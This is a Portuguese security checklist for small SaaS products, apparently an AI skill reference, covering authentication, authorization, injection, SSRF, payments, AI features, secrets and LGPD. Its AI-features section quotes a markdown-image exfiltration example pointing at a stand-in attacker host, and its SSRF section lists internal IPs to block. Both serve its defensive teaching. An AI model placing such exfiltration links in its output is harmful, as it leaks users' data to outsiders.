# Receitas por tema

Use o equivalente da stack real. Para armadilhas específicas de cada framework, veja `stacks.md`.

## Sumário
1. Contas do fundador
2. Senhas
3. Cadastro, login e recuperação de conta
4. Sessão, cookies e JWT
5. MFA
6. Login social e OAuth
7. Autorização (RBAC, dono do dado, multi-tenant)
8. Entrada e saída (injeção, XSS, CSRF)
9. Upload e arquivos
10. SSRF e redirecionamentos
11. APIs
12. Rate limit, robôs e abuso
13. Regras de negócio e concorrência
14. Pagamentos e webhooks
15. Features com IA
16. Front-end
17. Segredos
18. Dependências, CI/CD e cadeia de suprimentos
19. Infra, rede e ambientes
20. Domínio, DNS e e-mail
21. Headers, HTTPS e CORS
22. Dados sensíveis e criptografia
23. Logs, monitoramento e auditoria
24. Backup e recuperação
25. Resposta a incidentes
26. LGPD básica

---

## 1. Contas do fundador
O jeito mais comum de invadir um SaaS pequeno é invadir a conta do dono, não o código.
- 2FA (app autenticador ou chave física, não SMS quando houver opção) em: GitHub, hospedagem (Vercel, Render, AWS...), banco/BaaS (Supabase, Firebase), registrador do domínio, Cloudflare, e-mail, provedor de pagamento, Lovable e ferramentas de IA.
- Gerenciador de senhas (Bitwarden é grátis); senha única por serviço.
- Guardar os códigos de recuperação fora do computador.
- E-mail do fundador é a chave-mestra: ele recupera todas as outras contas. Proteja-o primeiro.

## 2. Senhas
- Guarde só o hash: Argon2id (preferido) ou bcrypt. Nunca texto puro, MD5, SHA sem sal ou AES.
- Use o do framework: Django já faz; Spring `BCryptPasswordEncoder`/`Argon2PasswordEncoder`; FastAPI `pwdlib` ou `argon2-cffi`; Node `argon2`; Supabase/Firebase Auth já fazem.
- Mínimo de 12 caracteres, aceitar até 64 ou mais, permitir espaço e colar. Tamanho vale mais que regra de símbolo.
- Não forçar troca periódica. Forçar troca só se houver sinal de vazamento.
- Bloquear senhas vazadas conhecidas (API Pwned Passwords do HIBP, modo k-anonymity, ou lista local das mais comuns).
- Mudar senha ou e-mail exige a senha atual (ou MFA) e envia aviso ao e-mail antigo.

## 3. Cadastro, login e recuperação de conta
- **Mensagem genérica:** "e-mail ou senha incorretos" no login; "se o e-mail existir, enviamos um link" no reset e no cadastro. Não revele se a conta existe.
- **Verificação de e-mail** antes de liberar o que for importante (convites, envio de e-mail, plano grátis com recursos caros).
- **Reset de senha:** token aleatório longo (biblioteca do framework), uso único, expira em 15–60 min, guardado como hash, invalidado quando a senha muda. Depois do reset, encerrar as outras sessões.
- **Link mágico (login por e-mail):** mesmas regras do reset; expira rápido; uso único.
- **Bloqueio:** prefira rate limit por IP e por conta e atraso progressivo a bloquear a conta de vez (bloqueio permanente vira ataque para trancar o usuário fora).
- **Convites de equipe:** token de uso único, expira, preso ao e-mail convidado, e o papel vem do convite no servidor, não do formulário.
- **Ações sensíveis** (trocar e-mail, senha, MFA, dados de recebimento, excluir conta): pedir a senha de novo ou o MFA na hora. Um link por e-mail sozinho não basta para essas ações. Troca de e-mail confirma pelo e-mail novo e avisa o antigo.
- **Excluir conta:** confirmação explícita, exige reautenticação, apaga ou anonimiza de fato (inclusive em serviços terceiros).

## 4. Sessão, cookies e JWT
- Prefira sessão do framework com cookie. Cookie com `HttpOnly`, `Secure`, `SameSite=Lax` (ou `Strict`), e prefixo `__Host-` quando possível.
- Gerar novo id de sessão no login e ao mudar de privilégio (evita session fixation).
- Expiração por inatividade e absoluta; logout invalida no servidor; botão "sair de todos os dispositivos".
- Não guarde token em `localStorage` (qualquer XSS rouba).
- **JWT, se usar:** biblioteca consagrada; verificar assinatura e fixar o algoritmo (nunca aceitar `none`); checar `exp`, `iss`, `aud`; vida curta (5–15 min) com refresh token com rotação e revogação; não colocar dado sensível no payload (ele só é codificado, não criptografado); segredo forte vindo do ambiente.

## 5. MFA
- TOTP (app autenticador): `pyotp`/`django-otp`, Keycloak, ou o MFA do provedor de identidade (Supabase Auth, Firebase, Clerk, Auth0). Passkeys/WebAuthn são ainda melhores quando o provedor oferecer.
- Códigos de recuperação (uso único, guardados como hash), segredo TOTP guardado criptografado, rate limit na verificação.
- Obrigatório para admin e equipe; opcional para usuário comum, ou obrigatório se o dado for muito sensível.
- Desligar o MFA exige reautenticação e avisa por e-mail.

## 6. Login social e OAuth
- Use biblioteca ou provedor pronto; não implemente o fluxo na mão.
- Fluxo authorization code com PKCE; parâmetro `state` conferido; lista exata de redirect URIs (sem curinga).
- Só ligar a conta social a uma conta existente pelo e-mail se o provedor disser que o e-mail é verificado.
- Pedir só os escopos necessários. Tokens de terceiros guardados criptografados.

## 7. Autorização (RBAC, dono do dado, multi-tenant)
- Papéis (admin, membro, leitor) checados em TODA rota e ação no servidor: Django groups/permissions, FastAPI `Depends(require_role(...))`, Spring `@PreAuthorize`, RLS no Supabase.
- **IDOR:** além do papel, filtre SEMPRE pelo dono. Busque `WHERE id = ? AND owner_id = usuario_atual`, nunca só pelo id. IDs aleatórios (UUID) ajudam, mas não substituem a checagem.
- **Multi-tenant:** todo acesso a dados leva o `tenant_id` vindo da sessão, nunca do corpo da requisição. Considere RLS do PostgreSQL como segunda camada (ou primeira, em Supabase).
- **Mass assignment:** nunca salve o corpo da requisição inteiro no modelo. Liste os campos permitidos; `role`, `owner_id`, `tenant_id`, `plan`, `is_admin`, `price`, `status` nunca vêm do cliente.
- Ações em lote (`DELETE /items?ids=...`, exportações) checam cada item.
- Painel admin: rota separada, MFA obrigatório, idealmente atrás de lista de IP ou SSO. "Entrar como usuário" (impersonation) só com log e aviso.
- Teste negativo para cada recurso novo (veja `testes.md`).

## 8. Entrada e saída (injeção, XSS, CSRF)
- Valide tipo, tamanho e formato no servidor: Pydantic, serializers do DRF, Bean Validation, Zod. Rejeite o que não conhece (lista do que é permitido, não do que é proibido).
- **SQL:** só ORM ou query parametrizada. Nunca concatenar texto, nem em `ORDER BY` (use lista fixa de colunas).
- **Comandos do sistema:** evite. Se precisar, lista de argumentos, sem shell, nunca com texto do usuário direto.
- **Caminhos de arquivo:** nunca montar com nome vindo do usuário (path traversal `../../`). Gere o nome no servidor.
- **XSS:** deixe o framework escapar. Cuidado com `dangerouslySetInnerHTML`, `v-html`, `|safe`, `innerHTML`, markdown renderizado. Se precisar de HTML do usuário, sanitize com DOMPurify ou `bleach`/`nh3`.
- **CSRF:** obrigatório com cookie de sessão (Django e Spring já trazem; ligue e não desligue). `SameSite` ajuda, mas não substitui.
- **Desserialização:** nunca `pickle`, `yaml.load` inseguro ou equivalente com dado de fora.
- **Regex:** cuidado com regex que trava com texto longo (ReDoS); limite o tamanho da entrada.
- **Exportar CSV/Excel:** prefixe com `'` células que começam com `=`, `+`, `-`, `@` (formula injection).

## 9. Upload e arquivos
- Limitar tamanho, quantidade e tipo. Conferir o tipo pelo conteúdo (magic bytes), não só pela extensão ou pelo `Content-Type`.
- Gerar o nome do arquivo no servidor; guardar fora da pasta pública, em storage (S3, R2, Supabase Storage) privado.
- Servir por URL assinada com validade curta, só para o dono autenticado; se possível, de outro domínio (ex.: `arquivos.seusaas.com`) com `Content-Disposition: attachment`.
- Nunca executar, descompactar sem limite (zip bomb) ou renderizar como HTML/SVG o que foi enviado. SVG pode carregar script: trate como arquivo, não como imagem, ou converta.
- Imagens: reprocessar (redimensionar/converter) remove metadados como localização (EXIF).
- Antivírus (ClamAV) se usuários trocam arquivos entre si.

## 10. SSRF e redirecionamentos
- **SSRF:** quando o servidor busca uma URL informada pelo usuário (webhook, prévia de link, importar por URL, IA lendo página), bloqueie IPs internos e de metadados (`127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.169.254`, `::1`, `fc00::/7`), confira o IP depois de resolver o DNS, limite redirecionamentos, tempo e tamanho, e permita só `https`. Melhor ainda: lista de domínios permitidos.
- **Open redirect:** `?next=` e `?redirect=` só aceitam caminhos internos ou domínios de uma lista.

## 11. APIs
- Autenticação em todo endpoint, inclusive os "internos" e os usados só pelo app mobile.
- Respostas trazem só os campos necessários (não devolva o objeto inteiro do banco, com hash de senha e campos internos).
- Paginação com limite máximo; filtros e ordenação por lista fixa.
- Erros genéricos para o cliente; detalhes só no log. Debug desligado em produção.
- Chaves de API para clientes: geradas aleatoriamente, mostradas uma vez, guardadas como hash, com escopo e prefixo identificável (ex.: `sk_live_...`) para o secret scanning achar.
- GraphQL: limitar profundidade e custo da query; desligar introspecção em produção.
- Documentação automática (`/docs`, Swagger) fechada ou com login em produção.

## 12. Rate limit, robôs e abuso
- Rate limit (middleware) em login, cadastro, reset de senha, MFA, envio de e-mail/SMS, busca, e endpoints caros (IA, relatórios, exportações). Por IP e por conta. Resposta 429.
- Exemplos: `slowapi` (FastAPI), throttling do DRF ou `django-ratelimit`, Bucket4j (Spring), `express-rate-limit` (Node), regras do Cloudflare.
- Captcha no cadastro e no reset: Cloudflare Turnstile (grátis) ou hCaptcha.
- Limites por plano e por usuário (quantidade de projetos, convites, e-mails enviados) checados no servidor.
- Considere bloquear e-mails descartáveis no plano grátis.
- Envio de e-mail e SMS é alvo de abuso (spam, "SMS pumping" que gera custo): limite forte e verificação.

## 13. Regras de negócio e concorrência
- Pense em "e se o usuário fizer isso duas vezes ao mesmo tempo?": cupom usado duas vezes, saldo gasto duas vezes, limite do plano furado. Use transação no banco, `SELECT ... FOR UPDATE` ou restrição `UNIQUE`, e chave de idempotência em operações que cobram ou criam algo.
- Valores negativos, zero, enormes e campos faltando: teste.
- Fluxos em etapas (checkout, onboarding): o servidor confere que a etapa anterior foi concluída.

## 14. Pagamentos e webhooks
- Nunca tocar em dado de cartão: use o checkout/elements do provedor (Stripe, Mercado Pago, Asaas, Pagar.me).
- Preço, plano e desconto vêm do servidor, nunca do front.
- Liberar o acesso pago só depois de confirmar no servidor: pelo **webhook com assinatura verificada** ou consultando a API do gateway com o id do pagamento. Nunca pelo redirecionamento de "sucesso" (que o usuário pode abrir na mão) nem por `status`/`email` vindos do cliente.
- URL de webhook difícil de adivinhar ajuda pouco: a proteção é a assinatura.
- Webhook: verificar assinatura, rejeitar evento antigo, processar de forma idempotente (o mesmo evento pode chegar duas vezes), responder rápido.
- Credenciais de integração com escopo mínimo, separadas entre teste e produção, rotacionáveis.

## 15. Features com IA
- **Prompt injection:** todo texto de fora (arquivo, página, e-mail, mensagem de outro usuário) pode conter ordens para a IA. Trate como dado, nunca como instrução de sistema.
- **A IA só alcança dados do usuário atual:** as ferramentas (tools) chamadas pela IA passam pela mesma autorização das rotas normais, com o id do usuário vindo da sessão, não do modelo.
- **Ações sensíveis** (apagar, enviar e-mail, pagar, mudar permissão) pedem confirmação humana.
- **Saída da IA é não confiável:** renderize como texto (escapado), nunca execute código, SQL ou comando gerado sem validar; links e imagens no markdown podem vazar dados (ex.: `![](https://atacante.com/?dados=...)`). Limite domínios de imagem.
- Não coloque segredos no prompt de sistema; considere que ele pode vazar.
- Limite de custo e de uso por usuário e por plano; alerta de gasto no provedor de IA.
- Dados pessoais enviados ao provedor de IA: avisar na política de privacidade, conferir se o provedor treina com eles e onde guarda (transferência internacional, LGPD).

## 16. Front-end
- Tudo que vai para o navegador é público: variáveis `NEXT_PUBLIC_*`, `VITE_*`, `REACT_APP_*`, o bundle JS e os source maps. Nada de segredo ali.
- **APIs pagas ou privadas nunca são chamadas direto do navegador** (OpenAI/Anthropic, gateway de pagamento com chave secreta, envio de e-mail): o front chama o seu back-end, que confere o usuário, aplica limites e só então chama o serviço.
- Desligar source maps públicos em produção (ou enviar só para a ferramenta de erros).
- Checagem de permissão no front é só para a interface; a regra real fica no servidor.
- Links externos com `rel="noopener noreferrer"`.
- Scripts de terceiros (analytics, chat) só de fontes confiáveis; cada um é uma porta de entrada. Considere Subresource Integrity em scripts de CDN.
- **PWA e service worker:** guarde em cache só arquivos estáticos (HTML, CSS, JS, ícones), nunca respostas de API com dados pessoais ou financeiros. Ao sair da conta, limpe caches, IndexedDB e storage.

## 17. Segredos
- Variáveis de ambiente ou cofre (GitHub Secrets, Doppler, AWS Secrets Manager, Vault, variáveis da hospedagem). Nunca no repo, no front, em log, em print ou em mensagem para a IA.
- `.env` no `.gitignore` desde o primeiro commit; `.env.example` só com nomes.
- Secret scanning e push protection ligados no GitHub; `gitleaks` no CI ou como pre-commit.
- Chaves diferentes para dev e produção.
- **Se vazar:** revogar e gerar nova na hora; apagar do histórico do git não basta (alguém pode já ter copiado). Depois, ver nos logs do provedor se a chave foi usada.

## 18. Dependências, CI/CD e cadeia de suprimentos
- Dependabot (ou Renovate) ligado; lockfile commitado; versões fixadas.
- Auditoria no CI: `pip-audit`, `npm audit`, `mvn dependency-check`/OWASP Dependency-Check, ou `osv-scanner` para várias linguagens.
- SAST no CI: Semgrep, CodeQL (grátis em repo público) ou SonarQube/SonarCloud.
- Antes de instalar: o pacote existe, tem muitos downloads, repo ativo e o nome está certo (cuidado com nomes parecidos e nomes inventados pela IA).
- GitHub Actions: `permissions:` mínimo (ex.: `contents: read`); fixar actions de terceiros pelo SHA do commit; cuidado com `pull_request_target` (não rode código de PR de estranho com seus segredos).
- Branch `main` protegida; deploy de produção só a partir dela.
- Para montar o pipeline completo (etapas, testes de segurança, exemplo de workflow), use a skill `seguranca-ci-devsecops`.

## 19. Infra, rede e ambientes
- Banco de dados sem acesso público pela internet (ou com lista de IP e senha forte e SSL); usuário do banco da aplicação sem `DROP`, sem superusuário, sem acesso a outros schemas.
- Ambientes separados: dev/staging e produção com bancos, chaves e contas diferentes. Não usar dados reais de clientes em desenvolvimento.
- Servidor próprio (VPS): só portas 80/443 abertas, SSH com chave (sem senha), sem login root, atualizações automáticas.
- Contas na nuvem (AWS, GCP): IAM de menor privilégio, sem chave de root, e **alerta de gasto** (um vazamento de chave vira conta de milhares).
- WAF/CDN na frente (Cloudflare grátis) antes de abrir ao público.
- Containers: imagem oficial e pequena, não rodar como root, sem segredos na imagem. Detalhes na skill `seguranca-docker`.
- **Vários frameworks ou serviços no mesmo projeto** (ex.: Django + FastAPI): uma única fonte de identidade e de permissões; os outros consultam essa fonte e não criam login próprio. Comunicação interna também autenticada.

## 20. Domínio, DNS e e-mail
- Registrador com 2FA e bloqueio de transferência; renovação automática (domínio expirado pode ser comprado por outro).
- Apagar registros DNS que apontam para serviços desligados (subdomain takeover: alguém cria um serviço com aquele nome e assume o seu subdomínio).
- **E-mail do domínio:** SPF, DKIM e DMARC configurados (comece com DMARC `p=none` para monitorar e depois suba para `quarantine`/`reject`). Sem isso, qualquer um manda e-mail falso em nome do seu SaaS.
- E-mails transacionais sem dado sensível no corpo; links com token de uso único.

## 21. Headers, HTTPS e CORS
- Produção só HTTPS, com redirecionamento de HTTP e HSTS. Certificado vem da hospedagem, do Cloudflare ou do Let's Encrypt; não implementar TLS no app.
- Headers: `Content-Security-Policy` (comece restritiva e ajuste), `X-Content-Type-Options: nosniff`, `frame-ancestors 'none'` (ou `X-Frame-Options: DENY`), `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy` desligando câmera/microfone/localização se não usar.
- CORS com lista explícita de origens; nunca `*` junto com credenciais; não refletir qualquer `Origin` recebida.
- Conferir em securityheaders.com depois do deploy.

## 22. Dados sensíveis e criptografia
- Colete o mínimo. Não peça CPF, data de nascimento ou endereço se não precisa.
- Campos muito sensíveis (tokens de terceiros, documentos, dados de saúde) criptografados em repouso (AES-GCM via biblioteca, ex.: `cryptography`/Fernet), com a chave fora do banco e do código.
- Mascarar em telas e logs (ex.: `***.***.123-45`).
- Links de download expiram e só valem para o dono autenticado.
- Definir por quanto tempo cada dado fica guardado e apagar depois (retenção).

## 23. Logs, monitoramento e auditoria
- Registrar: login (sucesso e falha), reset de senha, mudança de e-mail/senha/MFA, mudança de permissão, convites, exportação de dados, exclusão de conta, ações de admin, erros de autorização. Com quem, quando, IP e o quê, sem dado sensível.
- Ferramenta de erros (Sentry, grátis no plano pequeno) com remoção de dados sensíveis ligada.
- Alertas: pico de falhas de login, de 403/429, de erros 500, e de custo.
- Logs de auditoria que o usuário comum não consegue apagar; guardados por um prazo definido.

## 24. Backup e recuperação
- Backup automático e diário do banco, guardado em outro lugar (outra conta ou região), criptografado.
- Testar a restauração pelo menos uma vez e depois de mudanças grandes. Backup nunca testado não conta.
- Saber quanto dado pode perder (ex.: até 24 h) e quanto tempo leva para voltar.
- Storage de arquivos também precisa de backup ou versionamento.

## 25. Resposta a incidentes
Escreva antes de precisar (meia página basta):
1. **Conter:** tirar do ar a parte afetada, revogar e rotacionar chaves, encerrar sessões, bloquear contas comprometidas.
2. **Entender:** o que vazou, de quem, desde quando (por isso os logs importam).
3. **Corrigir** a causa e conferir que não há porta dos fundos.
4. **Avisar:** se houver risco ou dano relevante a titulares de dados pessoais, comunicar a ANPD e os afetados (o regulamento da ANPD pede a comunicação em até 3 dias úteis; confirme a regra atual e procure orientação jurídica).
5. **Registrar** o incidente e o que mudou depois.
- Tenha um e-mail de contato de segurança (ex.: `seguranca@seudominio`) e um `/.well-known/security.txt` para quem achar falha avisar.

## 26. LGPD básica (usuários no Brasil)
- Base legal definida para cada dado; consentimento claro quando for a base usada (sem caixinha pré-marcada).
- Política de privacidade em linguagem simples: o que coleta, por quê, com quem compartilha (inclusive IA, analytics, e-mail), por quanto tempo.
- Usuário consegue ver, corrigir, exportar e excluir os próprios dados.
- Dados que vão para fora do Brasil (a maioria dos provedores em nuvem): conferir as regras de transferência internacional.
- Cookies e analytics não essenciais só depois do consentimento.
- Para análise completa, use `auditoria-lgpd`. Isto não substitui orientação jurídica.
